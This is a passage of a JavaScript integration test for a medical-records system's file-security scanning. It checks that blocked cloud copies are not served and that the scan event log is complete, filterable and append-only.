  const rec4After = (await pool.query(`SELECT attachments FROM ${S}.medical_records WHERE id = $1`, [rec4.id])).rows[0].attachments[0];
  check('...its earlier stored copy is removed by the scan, keeping the cloud copy that failed to delete',
    rec4After.blockedBySecurity && rec4After.cloudStorage.length === 1 && rec4After.blockedBySecurity.cloud[0].outcome === 'failed');
  const stuck = await fetch(`${BASE}/api/medical-records/cloud-file?provider=google_drive&fileId=drive-stuck`, { headers: { Authorization: `Bearer ${users.admin.token}` } });
  check(`...and that cloud copy is never served (got ${stuck.status})`, stuck.status === 410);
  cloudStorage.deleteFile = realDelete;

  // ── the activity log ────────────────────────────────────────────────────────────────
  const ev = await api('GET', '/file-security/events?limit=500', users.admin.token);
  const kinds = new Set(obj(ev.body).items?.map((e) => e.event));
  check(`the log records uploads, passes, holds, refusals, releases, blocks, re-checks and matches (${[...kinds].join(',')})`,
    ['uploaded', 'passed', 'cleaned', 'quarantined', 'refused', 'released', 'blocked', 'rechecked', 'matched'].every((k) => kinds.has(k)));
  const relEv = ev.body.items.find((e) => e.event === 'released' && e.file_name === 'referral.docx');
  check('...with who released it and when', relEv && relEv.actor_name === 'Nurse Tester' && relEv.created_at && relEv.detail.uploadedBy === 'Doctor Tester');
  const filtered = await api('GET', '/file-security/events?event=blocked', users.admin.token);
  check('...and can be filtered by event', filtered.status === 200 && filtered.body.items.every((e) => e.event === 'blocked'));
  let appendOnly = false;
  try { await pool.query(`UPDATE ${S}.file_scan_events SET actor_name = 'someone else'`); } catch (e) { appendOnly = /append-only/.test(e.message); }
  check('...and cannot be edited', appendOnly);
  let noDelete = false;
  try { await pool.query(`DELETE FROM ${S}.file_scan_events`); } catch (e) { noDelete = /append-only/.test(e.message); }
  check('...or deleted', noDelete);

  db.release();
  report();
})().catch((e) => report(e));
